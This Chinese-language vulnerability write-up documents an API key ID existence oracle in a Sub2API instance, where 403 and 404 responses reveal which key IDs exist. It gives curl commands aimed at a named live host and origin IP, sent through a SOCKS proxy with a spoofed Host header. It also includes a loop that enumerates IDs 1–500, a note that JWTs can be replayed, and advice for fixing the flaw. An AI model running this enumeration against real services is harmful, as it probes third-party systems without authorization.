# Sub2API 用户面 API Key ID 存在性 oracle
# GET /api/v1/user/api-keys/{id}/usage/daily
#
# 原理：处理链是 ① JWT 认证 → ② 解析 path id → ③ 按 id 查 api_keys 表 → ④ 比对 owner。
#       ④ 的失败与 ③ 的失败返回的是两套完全不同的 body/状态码，于是 403/404 二分成了
#       "该 key-id 存在（但归别人）" / "该 key-id 不存在" 的存在性 oracle。

## 一、前置
# - 目标：Sub2API（Go + Gin）实例，用户面路由族 /api/v1/user/*，JWT 在 Authorization: Bearer。
# - 凭据：任意一枚 user 角色 JWT。Sub2API 自助注册即可获得（send-verify-code + register），
#         且 JWT 内的 bnd 指纹服务端并不校验，同一 token 可在任意 IP / UA 重放。
# - 通道：本实例（SNI=bitiantian.xyz，源站 47.85.10.247:443）直连源站 TLS 被拒，
#         必须走平台出口代理（mihomo SOCKS5 127.0.0.1:17890）+ --resolve 钉源站；
#         并且必须带 Host: localhost 才落到该 vhost。换成别的 Sub2API 实例时这三项按实际改。
# - 节奏：串行 ≥3s/请求（实测 3~4s 稳定），批量并发会触发限流。

TOK='<user JWT>'
CURL=(curl -k -sS --http1.1 --socks5-hostname 127.0.0.1:17890
      --resolve bitiantian.xyz:443:47.85.10.247 -H 'Host: localhost'
      -H "Authorization: Bearer $TOK")

## 二、步骤 0：验活（拿自己的 user_id 作阴性对照锚点）
"${CURL[@]}" https://bitiantian.xyz/api/v1/auth/me
# 200 2990B
# {"code":0,"message":"success","data":{"id":77,"email":"<REDACTED>","role":"user","balance":1,...}}

## 三、步骤 1：三态取样
for ID in 1 2 76 999999 abc 208; do
  "${CURL[@]}" -o "r_$ID.txt" -w "$ID  %{http_code}  %{size_download}B\n" \
    "https://bitiantian.xyz/api/v1/user/api-keys/$ID/usage/daily"
  sleep 3
done

## 四、步骤 2：判据（实测原始响应，逐字节）
# id=1       → 403 70B
#   {"code":403,"message":"Not authorized to access this API key's usage"}
# id=2       → 403 70B，与 id=1 sha256 完全一致（fb0e7e10cc1f…）
# id=76      → 404 71B
#   {"code":404,"message":"api key not found","reason":"API_KEY_NOT_FOUND"}
# id=999999  → 404 71B，与 id=76 sha256 完全一致（d40d5f6be77f…）
# id=abc     → 400 43B  {"code":400,"message":"Invalid API key ID"}
# id=208(自有) → 200 110B
#   {"code":0,"message":"success","data":{"days":30,"end_date":"2026-11-12","items":[],"start_date":"2026-10-14"}}
#
# 判定表：
#   403 / 70B  → 该 API Key ID 存在，但不属于当前 JWT 主体   ★ oracle 命中
#   404 / 71B  → 该 API Key ID 不存在
#   200 /110B  → 自己的 key（阴性对照，证明鉴权按 subject 判定而非无条件拒绝）
#   400 / 43B  → id 不是数字，ID 解析层直接拒（第三层独立语义）
#   401 / 58B  → {"code":"UNAUTHORIZED","message":"Authorization required"} 无 token/token 失效

## 五、步骤 3：自证（排除"统一拦截层伪造"这一最常见的误判）
sha256sum r_1.txt r_2.txt r_76.txt r_999999.txt
# 要求：
#   sha(r_1) == sha(r_2)           403 分支恒定，不是按 id 随机
#   sha(r_76) == sha(r_999999)     404 分支恒定
#   sha(403) != sha(404)           两分支语义独立（fb0e7e10cc1f vs d40d5f6be77f）
#   且 403 的 message 精确描述了本路由语义（"access this API key's usage"），
#   而 404 的 reason 是业务枚举 API_KEY_NOT_FOUND —— 同一条 WAF/兜底不可能产出这两套措辞。
# 另外 id=208 回 200 而非 403，说明归属判定确实在看 JWT subject。
# 三条同时成立，才能认定这是应用层真实分支，而不是拦截层回归。

## 六、步骤 4：逐 id 枚举
for ID in $(seq 1 500); do
  code=$("${CURL[@]}" -o "/tmp/k_$ID.txt" -w '%{http_code}' \
         "https://bitiantian.xyz/api/v1/user/api-keys/$ID/usage/daily")
  echo "$ID $code"
  sleep 3
done > keys_exist.txt
grep -c ' 403$' keys_exist.txt   # 403 数量 = 真实存在的 key-id 数量下界
# 注意：遇到 429 必须退避重试，不能把 429 计入"不存在"。

## 七、影响与定级
# 泄漏面只有"存在/不存在"1 bit：响应体不含 key 明文、key 前缀、邮箱、余额、用量数字，
# 也拿不到他人 key 的任何属性。可回答的业务问题："平台上哪些 API Key ID 已被真实创建/已售出"。
# 需要一枚有效 user JWT + 3~4s/请求的串行节奏，批量枚举成本高，故定 low。

## 八、修复建议（给防守方）
# - 把"不存在"与"无权访问"归一化成同一状态码同一 body（统一 404）；
# - 或改为按 JWT subject 过滤后查库（WHERE id=? AND user_id=?），查不到即 404，不区分原因。